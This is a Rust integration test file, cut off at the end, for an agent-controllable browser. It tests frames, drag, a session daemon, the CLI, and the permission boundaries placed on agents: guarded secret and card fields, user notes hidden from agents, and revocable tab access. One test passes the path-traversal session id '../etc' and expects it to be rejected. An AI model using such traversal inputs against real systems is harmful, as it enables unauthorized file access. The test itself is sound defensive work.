    let email = inside(&view, "textbox", "Email").unwrap();
    assert_eq!(
        a.call(
            "act.fill",
            json!({"page": p, "target": {"ref": email["ref"]}, "value": "x"})
        ),
        Err("unsupported".into())
    );
    // The page's own field next to it still works.
    let outer = node(&view, "textbox", "Outer field")["ref"].clone();
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": outer}, "text": "outside"}),
    );
    // What is the page's site's, or the user's to allow, doesn't go into the frame.
    let email = inside(&view, "textbox", "Email").unwrap();
    assert_eq!(
        a.call(
            "act.fill_secret",
            json!({"page": p, "target": {"ref": email["ref"]}, "prompt": "your code"})
        ),
        Err("forbidden".into())
    );
    let card = inside(&view, "textbox", "Card number").expect("the card field");
    assert!(
        a.call(
            "act.type",
            json!({"page": p, "target": {"ref": card["ref"]}, "text": "4111111111111111"})
        )
        .is_err(),
        "a card field in a frame is guarded as one in the page"
    );
    // The frame goes to its next document: the view follows, the old refs name nothing.
    let next = inside(&view, "link", "Next step").expect("the frame's link");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": next["ref"]}}),
    );
    let mut view = a.ok("tree.view", json!({"page": p}));
    let deadline = Instant::now() + Duration::from_secs(5);
    while inside(&view, "button", "Done").is_none() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(150));
        view = a.ok("tree.view", json!({"page": p}));
    }
    assert!(inside(&view, "button", "Done").is_some(), "{view}");
    assert!(
        a.call(
            "act.click",
            json!({"page": p, "target": {"ref": go["ref"]}})
        )
        .is_err(),
        "a ref of the frame's earlier document"
    );
    // A frame the page moves while the pointer is on its way.
    let p = a.ok("page.open", json!({"url": fx.url("/frames/outer?shift=1")}))["page"].clone();
    let mut view = a.ok("tree.view", json!({"page": p}));
    let deadline = Instant::now() + Duration::from_secs(8);
    while inside(&view, "button", "Continue").is_none() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(150));
        view = a.ok("tree.view", json!({"page": p}));
    }
    let go = inside(&view, "button", "Continue").expect("the frame's button");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": go["ref"]}}),
    );
    let view = a.ok("tree.view", json!({"page": p}));
    assert_eq!(
        inside(&view, "alert", "sent:").expect("the press landed in the moved frame")["name"],
        "sent::0#1",
        "{view}"
    );
    // The second press of the same button, with the page moving the frame on the pointer's second way to it.
    let p = a.ok(
        "page.open",
        json!({"url": fx.url("/frames/outer?shift=again")}),
    )["page"]
        .clone();
    let mut view = a.ok("tree.view", json!({"page": p}));
    let deadline = Instant::now() + Duration::from_secs(8);
    while inside(&view, "button", "Continue").is_none() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(150));
        view = a.ok("tree.view", json!({"page": p}));
    }
    let go = inside(&view, "button", "Continue").expect("the frame's button");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": go["ref"]}}),
    );
    let outer = node(&view, "textbox", "Outer field")["ref"].clone();
    a.ok("act.click", json!({"page": p, "target": {"ref": outer}}));
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": go["ref"]}}),
    );
    let view = a.ok("tree.view", json!({"page": p}));
    assert_eq!(
        inside(&view, "alert", "sent:").expect("both presses landed")["name"],
        "sent::0#2",
        "{view}"
    );
    app.quit();
}

/// IT-395: a frame of another site inside a closed shadow root, with a border and padding: listed as a frame with
/// what is in it (the browser's world reaches into closed roots; where the engine can't, the element that holds
/// the frame stands for it), and typed into and pressed where it really is, which the pointer tells before the
/// first press. A check box made see-through over a box drawn for it is listed and pressed.
#[test]
#[ignore]
fn it395_a_frame_the_page_hides() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/frames/hidden")}))["page"].clone();
    let inside = |v: &Value, role: &str, name: &str| -> Option<Value> {
        v["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|n| {
                n["role"] == role
                    && n["name"].as_str().is_some_and(|s| s.starts_with(name))
                    && !n["frame"].is_null()
            })
            .cloned()
    };
    let mut view = a.ok("tree.view", json!({"page": p}));
    let deadline = Instant::now() + Duration::from_secs(8);
    while inside(&view, "button", "Continue").is_none() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(150));
        view = a.ok("tree.view", json!({"page": p}));
    }
    let email = inside(&view, "textbox", "Email").expect("the hidden frame's field");
    assert_eq!(email["frame"], "localhost", "{email}");
    let typed = a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": email["ref"]}, "text": "lin@example.org"}),
    );
    assert_eq!(typed["trusted"], true, "{typed}");
    let go = inside(&view, "button", "Continue").unwrap();
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": go["ref"]}}),
    );
    // A check box made see-through over a box drawn for it is listed and pressed where it is.
    let remember = inside(&view, "checkbox", "Remember me").expect("the see-through check box");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": remember["ref"]}}),
    );
    let view = a.ok("tree.view", json!({"page": p}));
    assert_eq!(
        inside(&view, "alert", "sent:").expect("the press landed")["name"],
        "sent:lin@example.org:0#1",
        "{view}"
    );
    assert_eq!(
        inside(&view, "checkbox", "Remember me").unwrap()["state"]["checked"],
        true,
        "{view}"
    );
    app.quit();
}

/// IT-393: reading a page gives it no user activation. The browser's own calls into a page run without a gesture:
/// after an agent opened it, looked at it and read it, the page still counts as untouched; an agent's press is a
/// gesture, as a person's is.
#[test]
#[ignore]
fn it393_reading_a_page_is_no_gesture() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/activation")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/activation")}))["page"].clone();
    a.ok("tree.view", json!({"page": p}));
    a.ok("tree.read", json!({"page": p}));
    let title = |a: &mut Agent, p: &serde_json::Value| -> String {
        let pages = a.ok("page.list", json!({}));
        pages["pages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|pg| &pg["page"] == p)
            .and_then(|pg| pg["title"].as_str())
            .unwrap_or_default()
            .to_string()
    };
    a.ok(
        "wait.text",
        json!({"page": p, "text": "Press", "timeout_ms": 2000}),
    );
    let deadline = Instant::now() + Duration::from_secs(5);
    while !title(&mut a, &p).starts_with("idle:") && Instant::now() < deadline {
        a.ok("tree.view", json!({"page": p}));
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(title(&mut a, &p), "idle:false/false", "an agent's tab");
    // The user's own tab, which the browser reads too (its state, its selection). Its title is read from the
    // window: a test's script call into the page would itself be a gesture.
    let deadline = Instant::now() + Duration::from_secs(5);
    let own = |app: &mut App| {
        app.tabs()[0]["title"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    while !own(&mut app).starts_with("idle:") && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(own(&mut app), "idle:false/false", "the user's own tab");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#b"}}),
    );
    assert_eq!(title(&mut a, &p), "press:true", "a press is a gesture");
    app.quit();
}

/// IT-392: a page that moves a button while the pointer is on its way to it (something comes in above it) gets the
/// press on the button, where it is now, not on what took its place.
#[test]
#[ignore]
fn it392_a_press_follows_a_target_that_moved() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/moves")}))["page"].clone();
    let r = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#go"}}),
    );
    assert_eq!(r["trusted"], true, "{r}");
    let pages = a.ok("page.list", json!({}));
    let title = pages["pages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|pg| pg["page"] == p || pg["id"] == p)
        .map(|pg| pg["title"].clone());
    assert_eq!(title, Some(json!("pressed")), "{r} {pages}");
    app.quit();
}

/// IT-222: `act.drag`: HTML5 drag and drop (data transferred, the drag run by the browser: trusted) and dragging with
/// the pointer itself (a slider: a press, the way with the button held, a release, all trusted).
#[test]
#[ignore]
fn it222_drag() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/drag")}))["page"].clone();
    let r = a.ok(
        "act.drag",
        json!({"page": p, "target": {"selector": "#card"}, "to": {"selector": "#bin"}}),
    );
    assert_eq!(r["trusted"], true, "{r}");
    let read = |a: &mut Agent| {
        a.ok("tree.read", json!({"page": p}))["text"]
            .as_str()
            .unwrap()
            .to_string()
    };
    assert!(read(&mut a).contains("dropped card-1"), "{}", read(&mut a));
    // Dropped on the 300 px track's centre: the 20 px knob's left edge lands at 150 - 10.
    let r = a.ok(
        "act.drag",
        json!({"page": p, "target": {"selector": "#knob"}, "to": {"selector": "#track"}}),
    );
    assert_eq!(r["trusted"], true, "the pointer's own drag");
    let text = read(&mut a);
    assert!(
        text.contains("slider 140"),
        "the knob moved to the track's middle: {text}"
    );
    app.quit();
}

/// IT-223: the user's site notes: several notes per site, each with title, tags and content; a note with
/// only content is titled from its first line; written in the notes panel from the toolbar, kept across a
/// restart, and invisible to agents.
#[test]
#[ignore]
fn it223_site_notes() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    assert_eq!(app.state()["windows"][0]["site_notes"], json!([]));
    app.call(Command::Click {
        control: "notes".into(),
    });
    app.until("panel open", |s| s["windows"][0]["notes_open"] == true);
    // Content only: the title comes from it.
    app.call(Command::TypeNotes {
        text: "Use the staging login here\nuser: test".into(),
    });
    app.until("first note", |s| {
        s["windows"][0]["site_notes"][0]["title"] == "Use the staging login here"
    });
    // A second note with title and tags.
    app.call(Command::NotesAction {
        action: "new".into(),
    });
    app.call(Command::NotesField {
        field: "title".into(),
        text: "Checkout".into(),
    });
    app.call(Command::NotesField {
        field: "tags".into(),
        text: "Shop, #later".into(),
    });
    app.call(Command::TypeNotes {
        text: "Coupon CODE10 works".into(),
    });
    let st = app.until("two notes", |s| {
        s["windows"][0]["site_notes"]
            .as_array()
            .is_some_and(|n| n.len() == 2)
    });
    let notes = st["windows"][0]["site_notes"].clone();
    assert_eq!(
        notes[0],
        json!({"title": "Checkout", "tags": ["shop", "later"], "content": "Coupon CODE10 works"})
    );
    // Select the older one and delete it.
    app.call(Command::NotesAction {
        action: "select:1".into(),
    });
    app.call(Command::NotesAction {
        action: "delete".into(),
    });
    app.until("one left", |s| {
        s["windows"][0]["site_notes"]
            .as_array()
            .is_some_and(|n| n.len() == 1)
    });
    app.call(Command::Click {
        control: "notes".into(),
    });
    app.until("panel closed", |s| s["windows"][0]["notes_open"] == false);

    // Agents see nothing of it: not in their notes, not in views, not in the journal.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Same")}))["page"].clone();
    assert_eq!(a.ok("notes.list", json!({"page": p}))["notes"], json!([]));
    assert!(a.ok("tree.view", json!({"page": p}))["notes"].is_null());
    let journal = a.ok("journal.query", json!({"limit": 1000})).to_string();
    assert!(!journal.contains("CODE10"));

    std::thread::sleep(Duration::from_millis(1500)); // the 1 s save tick
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &[&fx.url("/page?title=Again")]);
    app.wait(None, "finished", 0);
    assert_eq!(
        app.state()["windows"][0]["site_notes"][0]["title"],
        "Checkout"
    );
    app.quit();
}

/// IT-224: headless engine host. `--headless`: no Dock icon (accessory), never active, never takes the
/// front, agent control on without the flag, and pages run unthrottled (timers, animation frames, visible).
#[test]
#[ignore]
fn it224_headless_host() {
    use serde_json::json;
    let fx = Fixtures::start();
    let front = || {
        let out = std::process::Command::new("lsappinfo")
            .arg("front")
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    let before = front();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let st = app.state();
    assert_eq!(st["activation_policy"], 1);
    assert_eq!(st["app_active"], false);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    // Network defaults of a headless session: no decryption (sites keep talking to WebKit itself), contents of the
    // agent's own tabs readable from the engine.
    let net = a.ok("net.config", json!({}));
    assert_eq!(
        (net["decrypt"].clone(), net["contents"].clone()),
        (json!(false), json!(true)),
        "{net}"
    );
    let p = a.ok("page.open", json!({"url": fx.url("/rate")}))["page"].clone();
    std::thread::sleep(Duration::from_millis(3500));
    let text = a.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    let parts: Vec<&str> = text.split_whitespace().collect();
    let get = |k: &str| -> u64 {
        parts
            .iter()
            .position(|p| *p == k)
            .and_then(|i| parts.get(i + 1))
            .and_then(|v| v.parse().ok())
            .unwrap_or(0)
    };
    assert!(get("timer") > 150 && get("raf") > 90, "throttled: {text}");
    assert!(text.contains("visible visible"), "{text}");
    assert_eq!(front(), before, "a host never takes the front");
    app.quit();
}

/// IT-225: the session daemon. `purowserd` creates a session with its own headless host, connects a client
/// to it (`session.attach`), survives its own `kill -9` without losing the host (a new daemon finds it running
/// and the agent's page is still there), and closes / reopens / deletes sessions.
#[test]
#[ignore]
fn it225_session_daemon() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let bundle = pw_stress::app::bundle_path().expect("PUROWSER_APP");
    let daemon_bin = bundle.join("Contents/MacOS/purowserd");
    let root = tempfile::tempdir().unwrap();
    // Whatever happens, no host or daemon outlives the test (a leftover would hold the test runner's pipes and
    // skew other tests' process metrics).
    struct Cleanup(std::path::PathBuf);
    impl Drop for Cleanup {
        fn drop(&mut self) {
            let _ = std::process::Command::new("pkill")
                .arg("-f")
                .arg(self.0.as_os_str())
                .status();
            std::thread::sleep(Duration::from_millis(200));
            pw_stress::app::remove_session_stores(&self.0);
        }
    }
    let _cleanup = Cleanup(root.path().to_path_buf());
    let socket = std::env::temp_dir()
        .join("pw")
        .join(format!("d-{}.sock", std::process::id()));
    let start = || {
        std::process::Command::new(&daemon_bin)
            .arg("--root")
            .arg(root.path())
            .arg("--socket")
            .arg(&socket)
            .env("PUROWSER_BACKGROUND", "1")
            .env("PUROWSER_NO_DIALOGS", "1")
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap()
    };
    let connect = || {
        let deadline = Instant::now() + Duration::from_secs(10);
        loop {
            if let Ok(s) = std::os::unix::net::UnixStream::connect(&socket) {
                s.set_read_timeout(Some(Duration::from_secs(60))).unwrap();
                return BufReader::new(s);
            }
            assert!(Instant::now() < deadline, "daemon socket");
            std::thread::sleep(Duration::from_millis(50));
        }
    };
    let mut next = 0;
    let mut rpc = |r: &mut BufReader<std::os::unix::net::UnixStream>,
                   method: &str,
                   params: Value|
     -> Result<Value, Value> {
        next += 1;
        writeln!(
            r.get_mut(),
            "{}",
            json!({"jsonrpc": "2.0", "id": next, "method": method, "params": params})
        )
        .unwrap();
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap_or_else(|_| panic!("{method}: {line:?}"));
        match v.get("error") {
            Some(e) => Err(e.clone()),
            None => Ok(v["result"].clone()),
        }
    };

    let mut daemon = start();
    let mut d = connect();
    let hello = rpc(&mut d, "hello", json!({"protocol": "0.1"})).unwrap();
    assert!(
        hello["capabilities"]["methods"]
            .as_array()
            .unwrap()
            .contains(&json!("session.attach"))
    );
    let s = rpc(&mut d, "session.create", json!({"name": "work"})).unwrap();
    assert_eq!(s["running"], true);
    let id = s["session"].clone();

    let mut c = connect();
    assert_eq!(
        rpc(&mut c, "session.attach", json!({"session": id})).unwrap()["name"],
        "work"
    );
    let h = rpc(
        &mut c,
        "hello",
        json!({"protocol": "0.1", "token": "worker"}),
    )
    .unwrap();
    assert_eq!(
        h["capabilities"]["headless"], false,
        "the host itself answers now"
    );
    let p = rpc(
        &mut c,
        "page.open",
        json!({"url": fx.url("/page?title=InSession")}),
    )
    .unwrap_or_else(|e| panic!("page.open in the session: {e}"))["page"]
        .clone();
    let text = rpc(&mut c, "tree.read", json!({"page": p})).unwrap()["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(text.contains("InSession"), "{text}");
    drop(c);

    // Hot durability: the daemon dies, the host doesn't; a new daemon carries on.
    daemon.kill().unwrap();
    daemon.wait().unwrap();
    let mut daemon = start();
    let mut d = connect();
    let list = rpc(&mut d, "session.list", json!({})).unwrap();
    assert_eq!(list["sessions"][0]["running"], true, "{list}");
    let mut c = connect();
    rpc(&mut c, "session.attach", json!({"session": id})).unwrap();
    rpc(
        &mut c,
        "hello",
        json!({"protocol": "0.1", "token": "worker"}),
    )
    .unwrap();
    assert_eq!(
        rpc(&mut c, "page.list", json!({})).unwrap()["pages"][0]["page"],
        p,
        "the agent's page survived"
    );
    drop(c);

    // A session with limits: they're listed, and the host refuses a page over `max_pages`.
    let limited = rpc(
        &mut d,
        "session.create",
        json!({"name": "small", "limits": {"max_pages": 1}}),
    )
    .unwrap();
    assert_eq!(limited["limits"]["max_pages"], 1, "{limited}");
    let mut l = connect();
    rpc(
        &mut l,
        "session.attach",
        json!({"session": limited["session"]}),
    )
    .unwrap();
    rpc(
        &mut l,
        "hello",
        json!({"protocol": "0.1", "token": "small"}),
    )
    .unwrap();
    let first = rpc(
        &mut l,
        "page.open",
        json!({"url": fx.url("/page?title=One")}),
    )
    .unwrap();
    let refused = rpc(
        &mut l,
        "page.open",
        json!({"url": fx.url("/page?title=Two")}),
    )
    .unwrap_err();
    assert_eq!(refused["data"]["kind"], "limit_exceeded", "{refused}");
    rpc(&mut l, "page.close", json!({"page": first["page"]})).unwrap();
    rpc(
        &mut l,
        "page.open",
        json!({"url": fx.url("/page?title=Two")}),
    )
    .unwrap();
    drop(l);
    rpc(
        &mut d,
        "session.delete",
        json!({"session": limited["session"]}),
    )
    .unwrap();

    // Health: a wanted session's host that dies is started again; a closed one is left stopped.
    let crashy = rpc(&mut d, "session.create", json!({"name": "crashy"})).unwrap();
    let dir = root.path().join(crashy["session"].as_str().unwrap());
    let pid = std::fs::read_to_string(dir.join("host.pid")).unwrap();
    unsafe { libc::kill(pid.trim().parse::<i32>().unwrap(), libc::SIGKILL) };
    let deadline = Instant::now() + Duration::from_secs(30);
    loop {
        let list = rpc(&mut d, "session.list", json!({})).unwrap();
        let running = list["sessions"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["session"] == crashy["session"] && s["running"] == true);
        let now = std::fs::read_to_string(dir.join("host.pid")).unwrap_or_default();
        if running && now.trim() != pid.trim() {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "the host wasn't restarted: {list}"
        );
        std::thread::sleep(Duration::from_millis(500));
    }
    rpc(
        &mut d,
        "session.close",
        json!({"session": crashy["session"]}),
    )
    .unwrap();
    std::thread::sleep(Duration::from_secs(7));
    let list = rpc(&mut d, "session.list", json!({})).unwrap();
    assert!(
        list["sessions"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["session"] == crashy["session"] && s["running"] == false),
        "closed on purpose, not restarted: {list}"
    );
    rpc(
        &mut d,
        "session.delete",
        json!({"session": crashy["session"]}),
    )
    .unwrap();

    // The MCP client reaches the same session through the daemon.
    let mut mcp = pw_mcp::client::Client::new(
        pw_mcp::client::Endpoint::Session {
            daemon: socket.clone(),
            session: id.as_str().unwrap().to_string(),
        },
        "worker",
    );
    let pages = mcp.call_raw("page.list", json!({})).unwrap();
    assert_eq!(pages["pages"][0]["page"], p);
    drop(mcp);

    // Closing a session keeps what changed just before: the host quits as on ⌘Q when the daemon stops it.
    let mut c = connect();
    rpc(&mut c, "session.attach", json!({"session": id})).unwrap();
    rpc(
        &mut c,
        "hello",
        json!({"protocol": "0.1", "token": "worker"}),
    )
    .unwrap();
    rpc(
        &mut c,
        "page.open",
        json!({"url": fx.url("/page?title=JustBeforeClose")}),
    )
    .unwrap();
    drop(c);
    rpc(&mut d, "session.close", json!({"session": id})).unwrap();
    assert_eq!(
        rpc(&mut d, "session.list", json!({})).unwrap()["sessions"][0]["running"],
        false
    );
    assert_eq!(
        rpc(&mut d, "session.open", json!({"session": id})).unwrap()["running"],
        true
    );
    let mut c = connect();
    rpc(&mut c, "session.attach", json!({"session": id})).unwrap();
    rpc(
        &mut c,
        "hello",
        json!({"protocol": "0.1", "token": "worker"}),
    )
    .unwrap();
    let pages = rpc(&mut c, "page.list", json!({})).unwrap().to_string();
    assert!(pages.contains("JustBeforeClose"), "{pages}");
    drop(c);
    rpc(&mut d, "session.delete", json!({"session": id})).unwrap();
    assert_eq!(
        rpc(&mut d, "session.list", json!({})).unwrap()["sessions"],
        json!([])
    );
    assert_eq!(
        rpc(&mut d, "session.attach", json!({"session": "../etc"})).unwrap_err()["data"]["kind"],
        "invalid_request"
    );
    daemon.kill().unwrap();
    let _ = daemon.wait();
    let _ = std::fs::remove_file(&socket);
}

/// IT-226: the `pw` CLI against a running browser: open, view, type with Enter, read, journal, close.
#[test]
#[ignore]
fn it226_cli() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let pw = pw_stress::app::bundle_path()
        .unwrap()
        .join("Contents/MacOS/pw");
    let profile = app.profile().to_path_buf();
    let run = |args: &[&str]| -> String {
        let out = std::process::Command::new(&pw)
            .arg("--profile")
            .arg(&profile)
            .args(args)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "pw {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    let opened = run(&["open", &fx.url("/keys")]);
    let page = opened.split_whitespace().next().unwrap().to_string();
    let view = run(&["view", &page]);
    let query = view.lines().find(|l| l.contains("\"Query\"")).expect(&view);
    let r = query
        .trim_start_matches('[')
        .split(']')
        .next()
        .unwrap()
        .to_string();
    run(&["type", &page, &r, "from the cli", "--enter"]);
    assert!(run(&["read", &page, "--text"]).contains("submitted from the cli"));
    assert!(run(&["read", &page]).starts_with("# Keys"));
    assert!(run(&["--json", "journal"]).contains("act.type"));
    assert!(run(&["pages"]).contains(&page));
    run(&["close", &page]);

    // A form as one action (the city list appears only after the country is picked).
    let opened = run(&["open", &fx.url("/apply")]);
    let form = opened.split_whitespace().next().unwrap().to_string();
    run(&[
        "fill-form",
        &form,
        "[name=name]",
        "Alex Doe",
        "--select",
        "[name=country]",
        "Germany",
        "--select",
        "[name=city]",
        "Berlin",
        "--check",
        "[name=terms]",
    ]);
    let tree: serde_json::Value = serde_json::from_str(&run(&["--json", "view", &form])).unwrap();
    assert_eq!(node(&tree, "textbox", "Full name")["value"], "Alex Doe");
    assert_eq!(node(&tree, "combobox", "City")["value"], "Berlin");
    assert_eq!(
        node(&tree, "checkbox", "I agree to the terms")["state"]["checked"],
        true
    );
    run(&["close", &form]);

    // Workflows from the terminal: save, list, show, run (its question answered on stdin), delete.
    let spec = format!(
        r#"{{"name": "cli-flow", "scope": {{"origin": "127.0.0.1"}}, "steps": [
            {{"kind": "open", "url": "{}"}},
            {{"kind": "input", "into": "who", "question": "Who?"}},
            {{"kind": "result", "value": "hello {{who}}"}}]}}"#,
        fx.url("/page?title=Flow")
    );
    let file = profile.join("cli-flow.json");
    std::fs::write(&file, spec).unwrap();
    run(&["workflow-save", file.to_str().unwrap()]);
    assert!(run(&["workflows"]).contains("cli-flow  v1"));
    assert!(run(&["workflow-show", "cli-flow"]).contains("2. ask \"Who?\" → who"));
    let mut child = std::process::Command::new(&pw)
        .arg("--profile")
        .arg(&profile)
        .args(["workflow-run", "cli-flow"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    use std::io::Write as _;
    child
        .stdin
        .take()
        .unwrap()
        .write_all(b"terminal\n")
        .unwrap();
    let out = child.wait_with_output().unwrap();
    assert!(
        String::from_utf8_lossy(&out.stdout).contains("hello terminal"),
        "{out:?}"
    );
    assert!(String::from_utf8_lossy(&out.stderr).contains("Who?"));
    // The run is in the agent's history.
    let journal = run(&["--json", "journal"]);
    assert!(
        journal.contains("workflow.saved") && journal.contains("workflow.done"),
        "{journal}"
    );
    run(&["workflow-delete", "cli-flow"]);
    assert!(!run(&["workflows"]).contains("cli-flow"));

    // Speculative workflows from the terminal, only with the flag: without it the command isn't one.
    let draft = format!(
        r#"{{"name": "cli-items", "scope": {{"origin": "127.0.0.1"}}, "params": ["i"], "steps": [
            {{"kind": "open", "url": "{}/wfpp/item/{{i}}"}},
            {{"kind": "read", "into": "page"}},
            {{"kind": "result", "value": "{{page}}"}}]}}"#,
        fx.url("").trim_end_matches('/')
    );
    let file = profile.join("cli-items.json");
    std::fs::write(&file, draft).unwrap();
    let spawn = [
        "workflow-spawn",
        file.to_str().unwrap(),
        "--items",
        r#"[{"i": 3}, {"i": 4}]"#,
        "--done",
        r#"[{"params": {"i": 1}, "result": "Item 1"}, {"params": {"i": 2}, "result": "$16.00"}]"#,
        "--wait",
    ];
    let without = std::process::Command::new(&pw)
        .arg("--profile")
        .arg(&profile)
        .args(spawn)
        .output()
        .unwrap();
    assert!(!without.status.success(), "{without:?}");
    assert!(
        !String::from_utf8_lossy(&without.stderr).contains("workflow-spawn"),
        "its help doesn't name it: {without:?}"
    );
    let mut with = vec!["--speculative-workflows"];
    with.extend(spawn);
    let out = run(&with);
    assert!(out.contains(": done (4/4 done)"), "{out}");
    assert!(out.contains("3 done Item 4"), "{out}");
    let run_id = out
        .split_whitespace()
        .nth(1)
        .unwrap()
        .trim_end_matches(':')
        .to_string();
    let status = run(&["--speculative-workflows", "workflow-status", &run_id]);
    assert!(status.contains("done (4/4 done)"), "{status}");
    let bad = std::process::Command::new(&pw)
        .arg("--profile")
        .arg(&profile)
        .args(["click", "p9.9", "1"])
        .output()
        .unwrap();
    assert!(!bad.status.success());
    app.quit();
}

/// IT-227: consented direct access. An agent asks to work in the user's tab; once allowed it can act there
/// only while the user looks elsewhere (trusted input, no focus taken), can't close it, and loses it on Revoke.
#[test]
#[ignore]
fn it227_consented_access() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/agent")]);
    app.wait(None, "finished", 0);
    let user_tab = tab_id(&app.active_tab());
    let profile = app.profile().to_path_buf();
    let ask = |minutes: u32| {
        let path = profile.clone();
        std::thread::spawn(move || {
            let mut a = Agent::connect(&path);
            a.ok("hello", json!({"protocol": "0.1", "token": "helper"}));
            a.call(
                "page.access_request",
                json!({"minutes": minutes, "timeout_ms": 30_000}),
            )
            .map_err(|_| a.last_error.clone())
        })
    };
    let req = ask(5);
    app.until("request bar", |s| {
        s["windows"][0]["agent_bar"]
            == "helper asks to work in this tab, with your sign-ins, for 5 minutes."
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Allow
    let granted = req.join().unwrap().expect("allowed");
    assert_eq!(granted["owner"], "human");
    let p = granted["page"].clone();
    assert!(p.as_str().unwrap().ends_with(&format!(".{user_tab}")));

    let mut a = Agent::connect(&profile);
    a.ok("hello", json!({"protocol": "0.1", "token": "helper"}));
    let since = 0;
    let send = node(&a.ok("tree.view", json!({"page": p})), "button", "Send")["ref"].clone();
    // The user is looking at it: the agent waits.
    assert_eq!(
        a.call("act.click", json!({"page": p, "target": {"ref": send}})),
        Err("paused_by_user".into())
    );
    // The user moves to another tab: the agent works in theirs, without taking focus.
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Elsewhere")),
        owner: None,
        background: Some(false),
    });
    app.wait(None, "finished", 0);
    let elsewhere = tab_id(&app.active_tab());
    assert_ne!(elsewhere, user_tab);
    let r = a.ok("act.click", json!({"page": p, "target": {"ref": send}}));
    assert_eq!(r["trusted"], true);
    assert!(
        a.ok("tree.read", json!({"page": p}))["text"]
            .as_str()
            .unwrap()
            .contains("trusted=true")
    );
    assert_eq!(
        app.state()["windows"][0]["responder_tab"],
        elsewhere,
        "the user's focus stays"
    );
    assert!(
        a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x["page"] == p)
    );
    assert_eq!(
        a.call("page.close", json!({"page": p})),
        Err("forbidden".into())
    );

    // Back to that tab: the bar says who can work there; Revoke ends it.
    app.call(Command::SelectTab { tab: user_tab });
    let bar = app.state()["windows"][0]["agent_bar"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        bar.starts_with("helper can work in this tab (5 min left)"),
        "{bar}"
    );
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Revoke
    assert!(app.state()["windows"][0]["agent_bar"].is_null());
    assert_eq!(
        a.call("tree.read", json!({"page": p})),
        Err("forbidden".into())
    );
    let kinds: Vec<String> = a.ok("events.poll", json!({"since": since}))["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["kind"].as_str().unwrap().to_string())
        .filter(|k| k.starts_with("tab."))
        .collect();
    assert_eq!(kinds, ["tab.access_granted", "tab.access_revoked"]);

    let req = ask(5);
    app.until("request bar", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|b| b.contains("asks to work"))
    });
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    }); // Deny
    assert_eq!(
